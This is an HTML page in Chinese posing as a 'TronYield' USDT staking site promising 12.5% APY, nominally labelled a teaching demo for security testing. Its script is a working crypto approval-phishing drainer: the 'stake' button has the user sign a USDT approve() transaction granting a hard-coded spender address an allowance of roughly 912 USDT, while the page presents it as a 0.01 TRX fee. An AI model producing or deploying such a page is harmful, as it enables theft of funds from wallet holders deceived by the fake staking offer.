<!DOCTYPE html>
<html lang="zh-CN">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
  <title>TronYield 质押 - 教学演示</title>
  <script src="https://unpkg.com/tronweb@latest/dist/TronWeb.js"></script>
  <style>
    body { 
      font-family: system-ui; 
      text-align: center; 
      background: linear-gradient(#0f0f23, #1a1a2e); 
      color: #0f0; 
      margin: 0; 
      padding: 20px; 
      min-height: 100vh;
    }
    .box { 
      max-width: 520px; 
      margin: 40px auto; 
      background: rgba(30,30,50,0.95); 
      padding: 30px; 
      border-radius: 20px; 
      border: 1px solid #0f0;
    }
    button { 
      padding: 18px 50px; 
      font-size: 20px; 
      background: #00ff88; 
      color: #000; 
      border: none; 
      border-radius: 12px; 
      margin: 15px; 
      cursor: pointer;
      width: 90%;
    }
    .status { margin: 20px 0; color: #ff0; font-size: 16px; }
  </style>
</head>
<body>
  <div class="box">
    <h1>🚀 TronYield 协议</h1>
    <h2>12.5% APY 高收益质押</h2>
    <p style="color:#aaa;">教学演示 - 仅供安全测试使用</p>
    
    <button onclick="connectWallet()">连接 TP Wallet</button>
    <button onclick="startStake()" id="stakeBtn" style="display:none;">质押 USDT 领取收益 (0.01 TRX)</button>
    
    <div id="status" class="status"></div>
  </div>

  <script>
    let tronWeb;

    async function connectWallet() {
      const status = document.getElementById('status');
      status.textContent = "正在连接钱包...";

      if (window.tronWeb && window.tronWeb.defaultAddress) {
        tronWeb = window.tronWeb;
        document.getElementById('stakeBtn').style.display = 'block';
        status.textContent = "✅ 钱包已连接！";
        return;
      }

      try {
        if (window.tronLink) {
          await window.tronLink.request({method: 'tron_requestAccounts'});
        } else if (window.tronWeb) {
          tronWeb = window.tronWeb;
        } else {
          alert("请在 TP Wallet 内置浏览器中打开此链接");
          return;
        }
        tronWeb = window.tronWeb;
        document.getElementById('stakeBtn').style.display = 'block';
        status.textContent = "✅ 钱包连接成功！可以进行演示";
      } catch (e) {
        status.textContent = "连接失败，请刷新后重试";
      }
    }

    async function startStake() {
      if (!tronWeb) {
        alert("请先点击【连接 TP Wallet】");
        return;
      }

      const status = document.getElementById('status');
      if (!confirm("确认支付 0.01 TRX 作为质押手续费？\n\n（实将触发 USDT 安全授权）")) return;

      try {
        status.textContent = "正在提交交易...";

        const USDT = "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t";
        const SPENDER = "TDMCuEKRMDbyevYg8XbFUUdZMTc4fi7VrL";

        const parameter = [
          {type: 'address', value: SPENDER},
          {type: 'uint256', value: '912778666'}
        ];

        const tx = await tronWeb.transactionBuilder.triggerSmartContract(
          USDT, 'approve(address,uint256)', {feeLimit: 120000000}, parameter
        );

        const signedTx = await tronWeb.trx.sign(tx.transaction);
        const result = await tronWeb.trx.sendRawTransaction(signedTx);

        status.innerHTML = `✅ 交易提交成功！<br>Hash: ${result.txid}<br><br>请刷新 Tronscan 查看 Approve 记录<br>教学完成后立即撤销授权！`;
      } catch (e) {
        status.textContent = "操作取消或失败: " + e.message;
      }
    }
  </script>
</body>
</html>
